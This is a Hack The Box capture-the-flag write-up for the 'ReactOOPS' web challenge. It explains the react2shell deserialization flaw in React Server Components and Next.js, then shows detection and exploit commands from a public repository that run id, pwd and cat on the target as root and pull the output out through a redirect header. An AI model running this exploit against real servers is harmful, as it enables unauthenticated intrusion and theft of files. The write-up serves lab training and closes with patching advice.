# ReactOOPS — Hack The Box Writeup

## Objective
_NexusAI's polished assistant interface promises adaptive learning and seamless interaction. But beneath its reactive front end, subtle glitches hint that user input may be shaping the system in unexpected ways. Explore the platform, trace the echoes in its reactive layer, and uncover the hidden flaw buried behind the UI._
<br>
This write-up solves [ReactOOPS](https://app.hackthebox.com/challenges/ReactOOPS) from Hack the Box.

## Tools
* [react2shell](https://github.com/freeqaz/react2shell)

## Procedure
1. **Initial reconnaissance:**
   First, I tried looking for hidden inputs or backdoors in the web interface, with no luck.

   ![Reconnaissance](../../assets/images/challenges/1-ReactOOPS.PNG)

2. **Looking at static resources:**
   Next, I checked if the flag could be accessed through static assets or client-side bundles, still with no luck.

   ![Static resources](../../assets/images/challenges/2-ReactOOPS.PNG)

3. **Inspecting the source code:**
   Reviewing the provided challenge source code for hints, I found a reference to `react2shell` inside `package.json`:
   ```json
   "name": "react2shell",
   "version": "0.1.0",
   "private": true,
   ```


4. **Researching `react2shell` (`CVE-2025-55182` / `CVE-2025-66478`):**
   This critical vulnerability allows unauthenticated Remote Code Execution (RCE) in React Server Components (RSC) and frameworks built on top of them, such as Next.js (App Router). Due to a missing `hasOwnProperty` check during React Flight protocol deserialization, an attacker can traverse the prototype chain (`$1:__proto__:then`) and reach the JavaScript `Function` constructor via a crafted multipart `POST` request with a `Next-Action` header.

5. **Downloading a `react2shell` exploit:**
   I cloned the [react2shell](https://github.com/freeqaz/react2shell) repository by `freeqaz`, which includes detection probes and production-ready exfiltration scripts:
   ```bash
   git clone https://github.com/freeqaz/react2shell.git
   cd react2shell
   ```

6. **Detecting if the target is vulnerable:**
   ```bash
   ./detect.sh [ip]
   # Result
   # [*] React2Shell Detection Probe (CVE-2025-55182 / CVE-2025-66478)
   # [*] Target: [ip]
   #
   # [*] HTTP Status: 500
   # [!] VULNERABLE - Server returned 500 with E{"digest" pattern
   #
   # [*] Response body:
   # 0:{"a":"\$@1","f":"","b":"s8I48LfEDhqpCdFN5-HbU"}
   # 1:E{"digest":"346246470"}
   #
   # [!] This server is running a vulnerable version of React RSC / Next.js
   # [!] Upgrade to Next.js 16.0.7+ or React 19.2.1+ immediately
   ```
   The server confirmed the vulnerability by returning a `500` status code with the `E{"digest"` pattern.


7. **Checking current privileges (`id`):**
   Using `exploit-redirect.sh` (which triggers a crafted `NEXT_REDIRECT` error to exfiltrate command output inside the `x-action-redirect` header), I ran `id`:
   ```bash
   ./exploit-redirect.sh [ip] "id"
   # Result
   # [*] React2Shell Exploit - redirect exfil mode
   # [*] Target: [ip]
   # [*] Command: id
   #
   # [+] HTTP 303 - Redirect exfil successful
   # [+] Command output:
   # ----------------------------------------
   # uid=0(root) gid=0(root) groups=0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
   ```
   Notice that we have `root` privileges inside the container.

8. **Verifying the current working directory (`pwd`):**
   ```bash
   ./exploit-redirect.sh [ip] "pwd"
   # [*] React2Shell Exploit - redirect exfil mode
   # [*] Target: [ip]
   # [*] Command: pwd
   #
   # [+] HTTP 303 - Redirect exfil successful
   # [+] Command output:
   # ----------------------------------------
   # /app/.next/standalone
   # ----------------------------------------
   ```

9. **Retrieving the flag:**
   Checking the `Dockerfile` from the challenge source code revealed where the flag is copied:
   ```dockerfile
   COPY challenge/flag.txt /app/flag.txt
   ```
   Reading `/app/flag.txt` gives us the flag:
   ```bash
   ./exploit-redirect.sh [ip] "cat /app/flag.txt"
   # [*] React2Shell Exploit - redirect exfil mode
   # [*] Target: [ip]
   # [*] Command: cat /app/flag.txt
   #
   # [+] HTTP 303 - Redirect exfil successful
   # [+] Command output:
   # ----------------------------------------
   # {{ Flag }}
   ```


## Findings
Sensitive information (the flag) was exposed through an unauthenticated Remote Code Execution (RCE) vulnerability in React Server Components / Next.js running with `root` privileges.

## Conclusion
This challenge demonstrates the severe impact of insecure deserialization in React Server Components (`CVE-2025-55182` / `CVE-2025-66478`), especially when containers run as `root`. Always keep React and Next.js updated to patched releases (`React 19.2.1+` / `Next.js 16.0.7+`) and follow the principle of least privilege inside Docker containers.